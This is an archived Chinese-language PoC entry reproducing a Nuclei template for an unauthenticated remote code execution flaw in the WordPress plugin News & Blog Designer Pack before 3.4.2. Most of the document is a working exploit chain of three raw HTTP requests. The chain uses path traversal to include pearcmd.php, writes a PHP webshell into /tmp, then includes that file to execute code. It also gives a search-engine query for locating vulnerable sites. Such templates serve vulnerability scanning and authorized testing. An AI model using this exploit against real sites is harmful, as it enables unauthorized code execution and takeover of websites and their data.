---
title: 'blog-designer-pack-rce: News & Blog Designer Pack < 3.4.2 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: News & Blog Designer Pack
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/blog-designer-pack-rce.yaml
biupoc_url: https://poc.biu.life/ti/Gc652G3cD_WQ4rWRZ1OMZRhUVjtG3sMnZzxy6GBf4GKTGwVBdObb89g-NgVy03qOyIXcQ-zG7LulcLhnvW5mHaRAVUAT9pYsI4MFgQ7T-ea3lW-iVPXL1XWqxVbbLAurDA
references:
- https://wpscan.com/vulnerability/3e7b0755-f1ff-4187-8ea1-93c76b747fe0/
- https://www.sentinelone.com/vulnerability-database/cve-2023-5815/
- https://github.com/advisories/GHSA-22hm-rh6h-j388
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/blog-designer-pack/news-blog-designer-pack-wordpress-blog-plugin-341-unauthenticated-remote-code-execution
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/blog-designer-pack
- https://app.opencve.io/cve/CVE-2023-5815
- https://nvd.nist.gov/vuln/detail/CVE-2023-5815
- https://seguridadwp.es/vulnerabilidades-wp/2023/10/cve-2023-5815-blog-designer-pack-rce-40b9a384
- https://pentest-tools.com/vulnerabilities-exploits/news-and-blog-designer-pack-wordpress-blog-plugin-341-unauthenticated-local-file-inclusion_28241
- https://hackhalt.com/threat/cve-2023-5815/
---

# blog-designer-pack-rce: News & Blog Designer Pack < 3.4.2 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Gc652G3cD_WQ4rWRZ1OMZRhUVjtG3sMnZzxy6GBf4GKTGwVBdObb89g-NgVy03qOyIXcQ-zG7LulcLhnvW5mHaRAVUAT9pYsI4MFgQ7T-ea3lW-iVPXL1XWqxVbbLAurDA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：News & Blog Designer Pack
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

News & Blog Designer Pack contains a local file inclusion vulnerability via user controlled $design variable extracted by POST parameter 'shrt_param' leading to Remote Code Execution via pearcmd.php. The vulnerability occurs within bdp_get_more_post function inside file bdp-ajax-functions.php.

## PoC

```yaml
id: blog-designer-pack-rce

info:
  name: News & Blog Designer Pack < 3.4.2 - Remote Code Execution
  author: iamnoooob,rootxharsh,pdresearch
  severity: critical
  description: |
    News & Blog Designer Pack contains a local file inclusion vulnerability via user controlled $design variable extracted by POST parameter 'shrt_param' leading to Remote Code Execution via pearcmd.php. The vulnerability occurs within bdp_get_more_post function inside file bdp-ajax-functions.php.
  reference:
    - https://twitter.com/frycos/status/1717571552470819285
    - https://wordpress.org/plugins/blog-designer-pack/
  metadata:
    verified: true
    max-request: 3
    google-query: inurl:"/wp-content/plugins/blog-designer-pack/"
  tags: wordpress,wp-plugin,lfi,wp,blogdesignerpack,rce,intrusive,vuln
variables:
  randomstr: "{{randstr_1}}"
  marker: "{{base64(randomstr)}}"

http:
  - raw:
      - |
        POST /wp-admin/admin-ajax.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        action=bdp_get_more_post
      - |
        POST /wp-admin/admin-ajax.php?+config-create+/&/<?=base64_decode($_GET[0])?>+/tmp/{{randstr}}.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        &action=bdp_get_more_post&shrt_param[design]=../../../../../../../../usr/local/lib/php/pearcmd
      - |
        POST /wp-admin/admin-ajax.php?0={{marker}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        &action=bdp_get_more_post&shrt_param[design]=../../../../../../../../tmp/{{randstr}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body_1, "\"success\":0")'
          - 'contains(body_2,"channel pear.php.net")'
          - 'contains_all(body_3, "{{randomstr}}", "success\":1")'
          - 'contains(header_3, "application/json")'
        condition: and
# digest: 4b0a004830460221008984afdaa36135f731a56013f856d353df0e8555a8000fb6246eeb72c4d5d2b9022100b4d1fd31ae2256e14514cf9c1990844b2fd3c2fc65691eeffa7f7c8f01940b4e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_blog-designer-pack-rce-news-blog-designer-pack-3-4-2-remote-code-execution.yaml`](../../pocs/2025/2025_blog-designer-pack-rce-news-blog-designer-pack-3-4-2-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/blog-designer-pack-rce.yaml
- https://wpscan.com/vulnerability/3e7b0755-f1ff-4187-8ea1-93c76b747fe0/
- https://www.sentinelone.com/vulnerability-database/cve-2023-5815/
- https://github.com/advisories/GHSA-22hm-rh6h-j388
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/blog-designer-pack/news-blog-designer-pack-wordpress-blog-plugin-341-unauthenticated-remote-code-execution
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/blog-designer-pack
- https://app.opencve.io/cve/CVE-2023-5815
- https://nvd.nist.gov/vuln/detail/CVE-2023-5815
- https://seguridadwp.es/vulnerabilidades-wp/2023/10/cve-2023-5815-blog-designer-pack-rce-40b9a384
- https://pentest-tools.com/vulnerabilities-exploits/news-and-blog-designer-pack-wordpress-blog-plugin-341-unauthenticated-local-file-inclusion_28241
- https://hackhalt.com/threat/cve-2023-5815/
